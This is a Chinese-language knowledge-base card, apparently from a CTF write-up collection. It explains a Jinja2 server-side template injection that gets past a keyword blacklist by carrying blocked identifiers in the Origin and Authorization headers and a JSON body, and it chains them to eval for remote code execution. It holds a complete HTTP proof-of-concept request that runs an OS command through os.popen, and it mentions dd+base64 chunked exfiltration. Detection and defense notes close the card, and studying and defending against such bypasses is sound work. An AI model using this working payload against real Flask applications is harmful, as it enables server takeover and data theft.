---
id: web-python-ssti-jinja2-request-header-selected-accessor-json-identifier-smuggle
title: Jinja2 SSTI 关键字黑名单：Origin 头动态指定 request 访问器、Authorization 头指定 __getitem__，JSON 数组整体携带被禁标识符拼出 eval RCE
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-request-accessor-indirection-header-json-identifier-smuggle
tags:
- ssti
- jinja2
- flask
- python
- waf-bypass
- request-object
- header
- json
- eval
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1026
  verified_at: '2026-12-10T05:13:28+08:00'
  notes: '已对照原文核对：开头 WAF 列表、注入参数 My_ins1de_w0r1d=%23} 闭合注释、Origin: json + Authorization: __getitem__ 使 request|attr(request.origin) 与 attr(request.authorization.type) 动态取 __getitem__、JSON 数组携带 __class__/__init__/__builtins__/__getitem__/eval/命令、config|attr(...)(...) 终点与原文 payload 完全一致；img/01/02/04 对应环境路由、werkzeug request 文件与 request 属性映射。与既有 char-pool 卡（request.mimetype 字符池+endpoint.4）、request.method 作键卡均不同构造，dedup 判 related，保留。未验证点：未在本机复跑靶场。'
url: /docs/web/python/ssti/web-python-ssti-jinja2-request-header-selected-accessor-json-identifier-smuggle/
draft: false
kb_aliases:
- request|attr(request.origin)
- Authorization 选 __getitem__
- request 对象取值绕过 WAF
- JSON 体携带被禁标识符
- print 语句替代 {{ }}
---

## 一句话结论

当 Flask/Jinja2 SSTI 的关键字黑名单只扫描注入参数本身、并禁掉 `_`、引号、`{{`/`}}`、`[`/`]` 和大量属性名时，可以把模板写成不含这些字面量的形式：`request|attr(request.origin)` 在渲染期按 Origin 头的值选择 `request` 的哪个访问器（如 `json`），`|attr(request.authorization.type)` 按 Authorization 头的值取得 `__getitem__` 方法，再用 `(i)` 调用代替下标语法；`__class__`/`__init__`/`__builtins__`/`__getitem__`/`eval` 及整段命令全部放在 JSON 数组体里，最终拼出 `config.__class__.__init__.__builtins__.__getitem__('eval')(命令)` 完成 RCE。所有被禁字符串都在请求的其他组件里，模板源码里一个都不出现。

## 原理

- **注入点与过滤范围**：题目把参数值拼进 `render_template_string('{#' + name + '#}')`，WAF 只对携带模板的那一个查询参数（如 `My_ins1de_w0r1d`）做黑名单子串检查；payload 先写 `%23}`（即 `#}`）闭合 Jinja 注释完成逃逸，再注入 `{%print(...)%}`。
- **为什么请求头能藏字符串**：渲染时 `request` 对象仍在模板上下文里，`request.json`、`request.args`、`request.cookies`、`request.origin`、`request.authorization` 等读取的是整个 HTTP 请求的各个组件，而 WAF 只检查了其中一个参数——头部、Cookie、JSON 体都不经过黑名单。
- **属性名的运行期求值**：Jinja 的 `attr` 过滤器等价 `getattr`，其参数可以在渲染期由其他表达式算出，所以“要访问哪个属性/方法”不必以字面量出现在模板源码里。
  - `request|attr(request.origin)`：Origin 头设为 `json` 时即 `getattr(request, 'json')`＝解析后的 JSON body；把 Origin 换成 `args`/`values`/`cookies`/`environ` 等即可切换取值源。
  - `|attr(request.authorization.type)`：Authorization 头写 `__getitem__`，Werkzeug 在单 token 时把整段作为 scheme 返回，于是得到列表的 `__getitem__` method-wrapper；`(0)`、`(1)`… 代替被禁的 `[0]` 下标。
- **完整链**：令 `Ai = request|attr(request.origin)|attr(request.authorization.type)(i)`，payload 为 `{%print((config|attr(A0)|attr(A1)|attr(A2)|attr(A3)(A4))(A5))%}`。JSON 数组第 0–5 项依次是 `__class__`、`__init__`、`__builtins__`、`__getitem__`、`eval`、`__import__('os').popen('id').read()`；`__builtins__['__getitem__']('eval')` 取出内建 eval，再以 `(A5)` 调用执行命令字符串。
- **为什么 WAF 全部落空**：模板源码里只有 `{%print(...)%}`、`|attr(...)`、`(i)` 和点号；黑名单里的 `{{`、`}}`、`[`、`]`、`_`、引号、`getattr`、`values`、`json`、`cookies`、`environ` 等一个都不作为字面量出现，`json`/`__getitem__` 只存在于请求头里。
- **request 属性到请求组件的映射（本题实测可用的取值面）**：`args`＝查询参数；`values`＝args+form（GET 参数优先返回）；`cookies`＝Cookie 头（可多值）；`json`＝JSON 体（列表/对象）；`authorization.type`＝Authorization scheme；`origin`＝Origin 头；`endpoint`＝路由函数名；`mimetype`＝Content-Type；`accept_mimetypes`＝Accept 头；`accept_charsets`＝Accept-Charset 头；`accept_encodings`＝Accept-Encoding 头；`referrer`＝Referer 头。

## 触发条件

- Flask + Jinja2 模板渲染用户可控内容（SSTI），模板上下文中暴露 `request` 与 `config`。
- WAF 黑名单只检查注入参数本身（不扫描/不联合分析整个请求的头部与 body），或至少头部/JSON 体在不过滤的情况下能被模板读到。
- 请求头可自定义；`Content-Type: application/json` 的请求体可写 JSON 数组。
- 渲染未使用 Jinja2 沙箱（普通 `render_template_string`），`attr` 过滤器可用。

## 利用步骤

1. 确认注入点与回显：`{%print(7*7)%}`，同时确认 WAF 检查范围——只改注入参数？额外参数/请求头是否被检查？
2. 若输入被包在 `{# ... #}` 注释里，先用 `%23}`（`#}`）闭合注释。
3. 验证 request 可用性与取值面：`{%print(request.endpoint)%}`、`{%print(request.origin)%}`（Origin 头给任意值）、`{%print(request.json.0)%}`（JSON 体 `["__class__"]`）。
4. 把 dunder 标识符与命令放进 JSON 数组；Origin 设为 `json`；Authorization 设为 `__getitem__`。
5. 发送 `{%print(...)%}` 链触发命令执行；把 JSON 数组第 5 项换成任意命令（读 flag、mv 到 static 目录等）。
6. 回显受限或文件过大时改用 dd+base64 分块外带等手法。

## PoC

```http
GET /H3dden_route?My_ins1de_w0r1d=Follow-your-heart-%23}{%print((config|attr(request|attr(request.origin)|attr(request.authorization.type)(0))|attr(request|attr(request.origin)|attr(request.authorization.type)(1))|attr(request|attr(request.origin)|attr(request.authorization.type)(2))|attr(request|attr(request.origin)|attr(request.authorization.type)(3))(request|attr(request.origin)|attr(request.authorization.type)(4)))(request|attr(request.origin)|attr(request.authorization.type)(5)))%} HTTP/1.1
Host: <target>
Content-Type: application/json
Origin: json
Authorization: __getitem__
Content-Length: <len>

["__class__","__init__","__builtins__","__getitem__","eval","__import__('os').popen('id').read()"]
```

说明：`Follow-your-heart-` 与 `#}` 闭合是题目入口的包装细节；核心是 `request|attr(request.origin)|attr(request.authorization.type)(i)` 六次展开。以上为按截图还原的链路，未在本机复跑。

## 变体与关联

- 同一赛题的另一路构造：[[web-python-ssti-jinja2-request-attribute-char-pool-eval-chunked-exfil]] 用 `request.mimetype`（Content-Type）字符池逐字符拼 dunder、`request.endpoint.4` 取 `_`；本卡是“整串走私”，把完整标识符放在头部/JSON 体里，机制不同。
- 无引号三源分载荷：[[web-python-ssti-jinja2-request-method-key-form-args-headers-slice]]，`request.method` 作键、form/args/header 各带一段。
- 从另一请求参数取 exec 载荷：[[web-python-ssti-noecho-dot-banned-request-params-exec-reverse-shell]]。
- 若连 `origin`/`authorization`/`args` 这些访问器名也被禁，可用 endpoint 字符下标把关键字拼回来（同批另一卡）。
- 边界：WAF 递归检查整个请求并对多源做联合/语义分析、request 被移出模板上下文、SandboxedEnvironment 禁用 `attr`、头部被网关改写或截断时失效。

## 检测与防御

- **检测**：模板参数中出现 `request|attr(` 与 `request.origin`/`request.authorization` 的组合；同一请求的 Origin 值与模板动态 attr 参数对应；JSON body 出现 `__class__`、`__builtins__`、`eval` 等 dunder 数组；`{%print(` 搭配 `%23}` 注释闭合；Content-Type 为 application/json 且 body 为标识符数组的请求。
- **防御**：不要把用户输入当模板渲染；必须渲染时使用 SandboxedEnvironment 并收紧全局；WAF 对整个请求（query/header/cookie/body）联合检查并在归一化后匹配，而不是只看单个参数；模板上下文中移除 `request`/`config` 等对象；对模板注入入口做代码审计与白名单渲染。
